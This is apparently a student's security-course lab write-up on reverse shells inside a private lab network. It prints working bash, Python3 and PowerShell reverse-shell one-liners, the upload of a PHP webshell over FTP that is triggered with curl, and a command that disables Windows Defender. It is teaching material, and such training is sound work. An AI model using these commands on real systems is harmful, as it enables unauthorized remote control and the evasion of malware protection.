# Bash Reverse Shell on Linux
1. Login to sec335-rocky(10.0.17.200) from kali using ssh and your cyber.local credentials.
2. Determine your DHCP address for your kali vm's eth0 (not wg0)
3. On Kali, Create a nc listener on 4449/tcp
4. On Rocky Use a native bash reverse shell to connect back to your listener
5. Interact with sec335-rocky over your kali nc session.

* Open 2 terminals
* Terminal 1:
```
ssh benjamin.gifford@cyber@10.0.17.200
(execute terminal 2 commands)
/bin/bash -i >& /dev/tcp/10.0.17.114/4449 0>&1
```
* Terminal 2:
```
ip a
nc -nlvp 4449
```
![image](https://user-images.githubusercontent.com/90120192/200450152-eb5aba2b-d7b2-4f54-82ef-7421f64c17d5.png)

### Deliverable 1.  Run wireshark, create a capture filter on 4449/tcp and capture a command or two entered through the nc session.  Provide a screenshot showing the followed tcp stream, similar to the screenshot below.
* Terminal 2:
```
pwd
whoami
ls /
```
![image](https://user-images.githubusercontent.com/90120192/200450807-f21e9625-f9e3-4552-a340-293cc351e6a2.png)

Deliverable 2. Try this out on Pippen by leveraging an uploaded webshell or reverse shell on pippen to run a similar command to connect back to a listener. 
* You may need to upload a small shell script to make this happen, particularly if you are using the simple-backdoor.php script. 
* Provide a screenshot similar to the one below that shows you invoking the reverse shell on the target via curl or your web browser and catching the connection on your kali box.

Open 2 terminals again
* T1:
```
cp /usr/share/webshells/php/simple-backdoor.php .
mv simple-backdoor.php gifford2.php
echo '/bin/bash -i >& /dev/tcp/10.0.99.43/4449 0>&1' > gifford.sh
ftp -i 10.0.5.25
ftp> cd upload
ftp> put gifford2.php
ftp> put gifford.sh
ls
exit
curl 'http://10.0.5.25/upload/gifford2.php?cmd=ls%20-l'
curl 'http://10.0.5.25/upload/gifford2.php?cmd=chmod%20777%20gifford.sh'

nc -nlvp 4449
(run T2 command)
whoami
hostname
```

* T2:
```
curl 'http://10.0.5.25/upload/gifford2.php?cmd=./gifford.sh'  
```
![image](https://user-images.githubusercontent.com/90120192/200472111-35edc194-bc6b-406f-b326-4689188703de.png)
![image](https://user-images.githubusercontent.com/90120192/200472158-83a8f953-caa9-46f4-ad24-ca76af488541.png)

# Windows Powershell Reverse Shell
The following powershell code is run via cmd.exe.  Change ATTACKERIP and ATTACKERPORT to the eth0 IP on kali and port you assigned to a nc listener.
* In cmd on Windows:
```
powershell -c "$client = New-Object System.Net.Sockets.TCPClient('10.0.17.114',4449); $stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0}; while(($i = $stream.Read($bytes, 0, $bytes.length)) -ne 0){;$data= (New-Object -TypeName System.Text.ASCIIENcoding).GetString($bytes,0,$i);$sendback = (iex $data 2>&1 | Out-String);$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"
```

To bypass virus protection (we are getting a bit devious and silly):
* in powershell, run
```
Set-MpPreference -DisableIntrusionPreventionSystem $true -DisableIOAVProtection $true -DisableRealtimeMonitoring $true -DisableScriptScanning $true -EnableControlledFolderAccess Disabled -EnableNetworkProtection AuditMode -Force -MAPSReporting Disabled -SubmitSamplesConsent NeverSend
```
* Go back to windows CMD and rerun the last command
* In Kali, rerun the nc command
```
nc -nlvp 4449
whoami
hostname
```

### Deliverable 3. Access your windows system on SEC335-WAN via remmina (so that you can copy paste). Provide a screenshot similar to the one below that shows the unsuccessful execution of powershell via cmd.exe followed by the successful reverse shell after you figure out how to turn off Windows Defender.
![image](https://user-images.githubusercontent.com/90120192/200475110-0019cb28-d872-47f2-9931-02e31fba6843.png)

### Deliverable 4. Hit the internet, see if you can create a python2,3 or php reverse shell on any of the linux targets. Provide a screenshot similar to the one below as well as the full text of the command used and the results of the id command invoked on the rocky through the reverse shell.
* Source: https://highon.coffee/blog/reverse-shell-cheat-sheet/
* dual kali terminals:

T1:
```
ssh benjamin.gifford@cyber@10.0.17.200
(exucute t2 cmd)
python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("10.0.17.114",4449));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);'
```

T2:
```
nc -nlvp 4449
```
![image](https://user-images.githubusercontent.com/90120192/200476534-d8da79a8-e021-4f0f-92a7-880bea505e52.png)

![image](https://user-images.githubusercontent.com/90120192/200476573-c1488b74-262c-4604-80e5-ae7fac872ef7.png)

***
# Reflection
Easy enough lab, except for that Deliverable 3 was a bit tricky.